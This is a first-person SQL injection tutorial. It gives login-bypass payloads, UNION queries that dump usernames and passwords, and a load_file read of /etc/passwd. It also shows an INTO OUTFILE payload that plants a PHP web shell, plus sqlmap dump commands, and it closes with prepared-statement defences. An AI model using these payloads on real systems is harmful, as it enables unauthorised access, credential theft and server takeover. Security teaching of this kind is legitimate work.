# Website Hacking - SQL Injection Vulnerabilities

## What is SQL?

SQL (Structured Query Language) is how web applications interact with databases. Basically every dynamic website uses it — to check logins, fetch content, store user data.

A typical query:
```sql
SELECT * FROM users WHERE username = 'admin' AND password = 'secret';
```

The application builds this query by inserting user-supplied values into a SQL template. If the input isn't properly sanitized, I can break out of the string context and inject my own SQL.

---

## Dangers of SQL Injection Vulnerabilities

SQL injection lets me:

- **Bypass authentication** — log in as any user without knowing the password
- **Extract data** — read the entire database (usernames, passwords, emails, credit cards)
- **Write files** — write a web shell to the server
- **Read files** — read system files like `/etc/passwd`
- **Execute OS commands** — on some database configurations

It's consistently in the OWASP Top 10 and responsible for countless real-world breaches.

---

## Discovering SQL Injections in POST

POST requests carry data in the request body — login forms, search boxes, registration forms.

### Manual testing

In a login form, try:

```
Username: admin'--
Password: anything
```

If the query becomes:
```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = 'anything'
```

The `--` comments out the rest. The password check is skipped. If I get logged in as admin, it's vulnerable.

Other test payloads:
```
'
''
admin'--
admin'#
' OR '1'='1
' OR 1=1--
' OR 'a'='a
```

### Using Burp Suite to intercept POST

1. Open Burp Suite → Proxy → Intercept On
2. Submit the login form
3. Burp catches the request
4. Modify the username/password field and forward

Look for error messages — `SQL syntax error near...` confirms injection is possible.

---

## Bypassing Login Pages Using SQL Injection

### Classic OR injection

```
Username: admin'--
Password: <anything>
```

Or in the password field:

```
Username: admin
Password: ' OR '1'='1'--
```

The query becomes:
```sql
SELECT * FROM users WHERE username='admin' AND password='' OR '1'='1'--'
```

`'1'='1'` is always true. The entire WHERE clause evaluates to true. I'm logged in.

### Logging in as any user without knowing their username

```
Username: ' OR 1=1 LIMIT 1--
Password: anything
```

Returns the first user in the database — usually the admin.

---

## Discovering SQL Injections in GET

GET requests pass parameters in the URL:

```
https://site.com/items?id=1
```

Test by adding a single quote:

```
https://site.com/items?id=1'
```

If the page breaks, throws an error, or behaves differently — it's likely injectable.

Test with boolean conditions:

```
https://site.com/items?id=1 AND 1=1    # should return normal result
https://site.com/items?id=1 AND 1=2    # should return empty/different result
```

If behavior changes between those two, the parameter is injectable.

---

## Reading Database Information

Once I've confirmed injection, I extract the database structure.

### Finding the number of columns

```sql
-- Add ORDER BY and increment until error
id=1 ORDER BY 1--    # works
id=1 ORDER BY 2--    # works
id=1 ORDER BY 3--    # works
id=1 ORDER BY 4--    # error → 3 columns exist
```

### UNION attack to extract data

```sql
-- Inject a UNION SELECT to add extra rows to the output
id=1 UNION SELECT NULL,NULL,NULL--        # 3 NULLs for 3 columns
id=1 UNION SELECT 1,2,3--                 # find which columns are reflected in output
id=1 UNION SELECT 1,database(),3--        # get current database name
id=1 UNION SELECT 1,user(),3--            # get current database user
id=1 UNION SELECT 1,version(),3--         # get database version
```

---

## Discovering Database Tables

```sql
-- List all tables in the current database
id=1 UNION SELECT 1,table_name,3 FROM information_schema.tables 
     WHERE table_schema=database()--

-- List all databases
id=1 UNION SELECT 1,schema_name,3 FROM information_schema.schemata--
```

---

## Extracting Sensitive Data From The Database

```sql
-- List all columns in the 'users' table
id=1 UNION SELECT 1,column_name,3 FROM information_schema.columns 
     WHERE table_name='users'--

-- Extract usernames and passwords
id=1 UNION SELECT 1,concat(username,':',password),3 FROM users--

-- Extract multiple rows using GROUP_CONCAT
id=1 UNION SELECT 1,group_concat(username,':',password SEPARATOR '\n'),3 FROM users--
```

---

## Reading & Writing Files On The Server Using SQL Injection Vulnerability

### Reading files

```sql
-- Read /etc/passwd
id=1 UNION SELECT 1,load_file('/etc/passwd'),3--
```

Requires the database user to have `FILE` privilege.

### Writing files (web shell)

```sql
-- Write a PHP web shell to the web root
id=1 UNION SELECT 1,'<?php system($_GET["cmd"]); ?>',3 
     INTO OUTFILE '/var/www/html/shell.php'--
```

Then access:
```
https://targetsite.com/shell.php?cmd=whoami
```

Requires:
- `FILE` privilege for the database user
- Write permission to the web root
- `secure_file_priv` must allow the path

---

## Discovering SQL Injections & Extracting Data Using SQLmap

SQLmap automates the entire SQL injection process — detection, database enumeration, and data extraction.

```bash
# Test a URL for SQL injection
sqlmap -u "https://targetsite.com/items?id=1"

# Automatically find and exploit
sqlmap -u "https://targetsite.com/items?id=1" --dbs

# Get tables in a specific database
sqlmap -u "https://targetsite.com/items?id=1" -D database_name --tables

# Get columns in a table
sqlmap -u "https://targetsite.com/items?id=1" -D database_name -T users --columns

# Dump all data from a table
sqlmap -u "https://targetsite.com/items?id=1" -D database_name -T users --dump

# POST request
sqlmap -u "https://targetsite.com/login" \
       --data "username=admin&password=test" \
       --dbs

# With cookies (for authenticated pages)
sqlmap -u "https://targetsite.com/profile?id=1" \
       --cookie "session=abc123" \
       --dbs

# Dump everything
sqlmap -u "https://targetsite.com/items?id=1" --dump-all
```

`--level` and `--risk` control how aggressively sqlmap tests (default 1/1, max 5/3).

---

## The Right Way To Prevent SQL Injection Vulnerabilities

### Prepared statements (parameterized queries)

This is the actual fix. The query structure is defined separately from the data, so user input can never be interpreted as SQL.

**PHP with PDO:**
```php
// Vulnerable
$query = "SELECT * FROM users WHERE username = '$username'";

// Safe
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);
$user = $stmt->fetch();
```

**Python with psycopg2:**
```python
# Vulnerable
cursor.execute("SELECT * FROM users WHERE username = '%s'" % username)

# Safe
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
```

**Node.js with mysql2:**
```javascript
// Vulnerable
db.query(`SELECT * FROM users WHERE username = '${username}'`);

// Safe
db.query('SELECT * FROM users WHERE username = ?', [username]);
```

### Additional defenses

- Use a web application firewall (WAF) to catch common injection patterns
- Run the database with least privilege — the web app user shouldn't have `FILE` or `GRANT` privileges
- Never display raw SQL error messages to users
- Input validation — whitelist expected characters, reject unexpected ones

> Prepared statements alone are enough to prevent SQL injection. Everything else is defense-in-depth.

---


_@kayShahbaaz (kayn0x)_
